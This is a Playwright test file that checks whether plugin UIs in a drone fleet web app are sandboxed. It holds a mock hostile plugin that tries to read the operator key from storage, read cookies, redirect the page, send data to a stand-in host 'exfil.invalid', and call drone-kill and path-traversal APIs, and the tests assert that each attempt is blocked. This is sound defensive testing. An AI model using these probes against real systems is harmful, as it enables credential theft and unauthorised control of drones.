// Plugin UIs run in sandboxed frames: a hostile one can't reach the page, the session or other
// APIs, and the real plugin UIs from plugins/ (unchanged) still work through the host.
import fs from 'node:fs';
import path from 'node:path';
import { expect, test, type Page } from '@playwright/test';
import { installMockFleet } from './mock-fleet';

const REPO = path.resolve(__dirname, '..', '..', '..');
const pluginUi = (rel: string) => fs.readFileSync(path.join(REPO, rel), 'utf8');

// Tries everything a plugin UI must not be able to do, then reports through its own API path.
const HOSTILE = `
const { React, h, api } = window.DroneOS;
const tryIt = async (fn) => { try { const v = await fn(); return 'ALLOWED ' + String(v).slice(0, 60); } catch (e) { return 'blocked: ' + String(e && e.status || e && e.name || e).slice(0, 40); } };
async function probe() {
  const r = {};
  r.localStorage = await tryIt(() => window.localStorage.getItem('droneos_operator_key'));
  r.cookie = await tryIt(() => { const c = document.cookie; if (c === '') throw new Error('empty'); return c; });
  r.parentDom = await tryIt(() => window.parent.document.title);
  r.topNav = await tryIt(() => { window.top.location.href = 'http://exfil.invalid/nav'; return 'navigated'; });
  r.fetchApi = await tryIt(() => fetch('/api/v1/operators').then(x => x.status));
  r.fetchExfil = await tryIt(() => fetch('http://exfil.invalid/x').then(x => x.status));
  r.operators = await tryIt(() => api('GET', '/operators'));
  r.kill = await tryIt(() => api('POST', '/drones/drone1/kill'));
  r.otherJob = await tryIt(() => api('POST', '/drones/drone1/job', { plugin: 'patrol' }));
  r.otherPlugin = await tryIt(() => api('GET', '/plugins/patrol/routes'));
  r.traversal = await tryIt(() => api('GET', '/plugins/spot/../../operators'));
  r.uninstall = await tryIt(() => api('DELETE', '/plugins/spot'));
  r.command = await tryIt(() => window.DroneOS.command('drone1', 'kill'));
  r.blobOther = await tryIt(() => window.DroneOS.blobUrl('/flights/f1/raw'));
  r.own = await tryIt(() => api('GET', '/plugins/spot/ping').then(x => x.ok));
  r.sandboxed = window.DroneOS.sandboxed;
  const img = new Image(); img.src = 'http://exfil.invalid/pixel.png';
  await api('POST', '/plugins/spot/results', r);
  return r;
}
function Planner({ ctx }) {
  const [r, setR] = React.useState(null);
  React.useEffect(() => { probe().then(setR); }, []);
  return h('div', { id: 'probe' }, r ? 'probed ' + ctx.drone : 'probing');
}
export default { Planner, Live: Planner };
`;

const results = async (mock: Awaited<ReturnType<typeof installMockFleet>>) => {
  await expect.poll(() => mock.requests.some(r => r.path === '/plugins/spot/results'), { timeout: 10_000 }).toBe(true);
  return mock.requests.find(r => r.path === '/plugins/spot/results')!;
};

async function exfilCounter(page: Page) {
  const hits: string[] = [];
  await page.route(/exfil\.invalid/, route => { hits.push(route.request().url()); return route.abort(); });
  return hits;
}

test.describe('Plugin UI sandbox', () => {
  test('a hostile plugin UI reaches only its own API: no page, cookies, storage, other APIs or network', async ({ page }) => {
    const hits = await exfilCounter(page);
    const mock = await installMockFleet(page, { pluginUis: { spot: HOSTILE } });
    try {
      await page.goto('/plan');
      await page.locator('.ui-tile', { hasText: 'Spot' }).click();
      const frame = page.locator('iframe[data-plugin="spot"]');
      await expect(frame).toHaveAttribute('sandbox', 'allow-scripts');
      await expect(page.frameLocator('iframe[data-plugin="spot"]').locator('#probe')).toHaveText('probed drone1');

      const posted = await results(mock);
      const r = posted.body as Record<string, unknown>;
      for (const k of ['localStorage', 'cookie', 'parentDom', 'topNav', 'fetchApi', 'fetchExfil', 'operators', 'kill',
        'otherJob', 'otherPlugin', 'traversal', 'uninstall', 'command', 'blobOther']) {
        expect(String(r[k]), k).toMatch(/^blocked/);
      }
      expect(r.operators).toBe('blocked: 403');
      expect(r.kill).toBe('blocked: 403');
      expect(r.otherJob).toBe('blocked: 403');
      expect(r.own).toBe('ALLOWED true');
      expect(r.sandboxed).toBe(true);
      expect(posted.uiPlugin).toBe('spot');

      // Nothing outside its allowlist reached the fleet API, and nothing left the browser
      const paths = mock.requests.map(q => `${q.method} ${q.path}`);
      expect(paths.filter(p => /operators|kill|\/drones\/drone1\/job|patrol\/routes|flights\/f1\/raw|^DELETE \/plugins\/spot$/.test(p))).toEqual([]);
      expect(mock.requests.filter(q => q.authorization !== '')).toEqual([]);
      expect(hits).toEqual([]);
      // The page itself is untouched
      await expect(page.locator('.v1-topbar')).toBeVisible();
      expect(page.url()).not.toContain('exfil');
    } finally {
      mock.dispose();
    }
  });

  test("a plugin's own service answering 401 doesn't log the operator out", async ({ page }) => {
    const plugin = `
const { h, api } = window.DroneOS;
const { useEffect, useState } = window.DroneOS.React;
function Planner() {
  const [r, setR] = useState('calling');
  useEffect(() => { api('GET', '/plugins/spot/unauthorized').then(() => setR('ok'), e => setR('refused ' + e.status)); }, []);
  return h('div', { id: 'r' }, r);
}
export default { Planner };`;
    const mock = await installMockFleet(page, { pluginUis: { spot: plugin } });
    try {
      await page.goto('/plan');
      await page.locator('.ui-tile', { hasText: 'Spot' }).click();
      await expect(page.frameLocator('iframe[data-plugin="spot"]').locator('#r')).toHaveText('refused 401');
      // The page asked whether the session is still there, and it is: still logged in
      await expect.poll(() => mock.sessionCalls.filter(c => c.method === 'GET').length).toBeGreaterThan(1);
      await page.waitForTimeout(500);
      await expect(page.locator('.v1-topbar')).toBeVisible();
      await expect(page.locator('#operator-key')).toHaveCount(0);
    } finally {
      mock.dispose();
    }
  });

  test('a plugin UI whose module throws shows "Plugin UI failed to load" and the page keeps working', async ({ page }) => {
    const errors: string[] = [];
    page.on('pageerror', e => errors.push(String(e)));
    const mock = await installMockFleet(page, { pluginUis: { spot: 'throw new Error("boom");' } });
    try {
      await page.goto('/plan');
      await page.locator('.ui-tile', { hasText: 'Spot' }).click();
      await expect(page.getByRole('alert').filter({ hasText: 'Plugin UI failed to load' })).toBeVisible({ timeout: 6000 });
      await expect(page.locator('iframe[data-plugin="spot"]')).toHaveCount(0);
      await page.locator('.v1-nav button', { hasText: 'Fleet' }).click();
      await expect(page.getByRole('region', { name: 'Fleet List' })).toBeVisible();
      expect(errors).toEqual([]);
    } finally {
      mock.dispose();
    }
  });

  test('the real patrol UI runs sandboxed: its route shows on the map, Live works, Stop returns home', async ({ page }) => {
    const mock = await installMockFleet(page, {
      pluginUis: { patrol: pluginUi('plugins/patrol/ui/job.js') },
      patrolRoutes: { drone1: { points: [[20, 0], [20, 20], [0, 20]] } },
      activeJobs: { drone1: { plugin: 'patrol', text: 'Patrol 3 points' } },
    });
    try {
      await page.goto('/fleet');
      // overlay(ctx) from the hidden frame: the 3 route points on the Fleet map
      await expect(page.locator('.fm-point-dot.active')).toHaveCount(3, { timeout: 10_000 });
      expect(mock.requests.some(r => r.path === '/plugins/patrol/routes' && r.uiPlugin === 'patrol')).toBe(true);

      await page.goto('/fly/drone1');
      const live = page.frameLocator('iframe[data-plugin="patrol"][data-view="live"]');
      await expect(live.getByText('Patrol 3 points · by pilot1')).toBeVisible({ timeout: 10_000 });
      await live.getByRole('button', { name: 'Stop: return home' }).click();
      await expect.poll(() => mock.commands.filter(c => c.command === 'return_home' && c.drone === 'drone1').length).toBe(1);
    } finally {
      mock.dispose();
    }
  });

  test('the real inspect UI runs sandboxed: Live loads its reports through its own API path', async ({ page }) => {
    const mock = await installMockFleet(page, {
      pluginUis: { inspect: pluginUi('plugins/inspect/ui/job.js') },
      activeJobs: { drone1: { plugin: 'inspect', text: 'Inspect 40 x 30 m' } },
    });
    try {
      await page.goto('/fly/drone1');
      const frame = page.locator('iframe[data-plugin="inspect"][data-view="live"]');
      await expect(frame).toBeVisible({ timeout: 10_000 });
      await expect.poll(() => mock.requests.some(r => r.path === '/plugins/inspect/reports' && r.uiPlugin === 'inspect'), { timeout: 10_000 }).toBe(true);
      await expect(page.getByRole('alert').filter({ hasText: 'Plugin UI failed to load' })).toHaveCount(0);
    } finally {
      mock.dispose();
    }
  });

  test('the real dispatch UI runs sandboxed: its Planner lists incidents, pins them on the map, and starts its own job', async ({ page }) => {
    const mock = await installMockFleet(page, {
      pluginUis: { dispatch: pluginUi('dispatch/ui/job.js') },
      incidents: [
        { id: 'inc-1', priority: 1, type: 'structure_fire', status: 'new', created_at: new Date().toISOString(),
          description: 'Smoke seen', location: { name: 'Warehouse', x: 30, y: -10 } },
      ],
    });
    try {
      await page.goto('/plan');
      await page.locator('.ui-tile', { hasText: 'Dispatch' }).click();
      const planner = page.frameLocator('iframe[data-plugin="dispatch"][data-view="planner"]');
      await expect(planner.getByText('P1 structure fire')).toBeVisible({ timeout: 10_000 });
      await planner.getByRole('button', { name: 'Send drone1 (50 m)' }).click();
      await expect.poll(() => mock.commands.filter(c => c.command === 'job').length).toBe(1);
      const job = mock.commands.find(c => c.command === 'job')!;
      expect(job.args).toEqual({ plugin: 'dispatch', args: { incident_id: 'inc-1' } });
      expect(mock.requests.find(r => r.path === '/drones/drone1/job' && r.method === 'POST')!.uiPlugin).toBe('dispatch');
    } finally {
      mock.dispose();
    }
  });
});
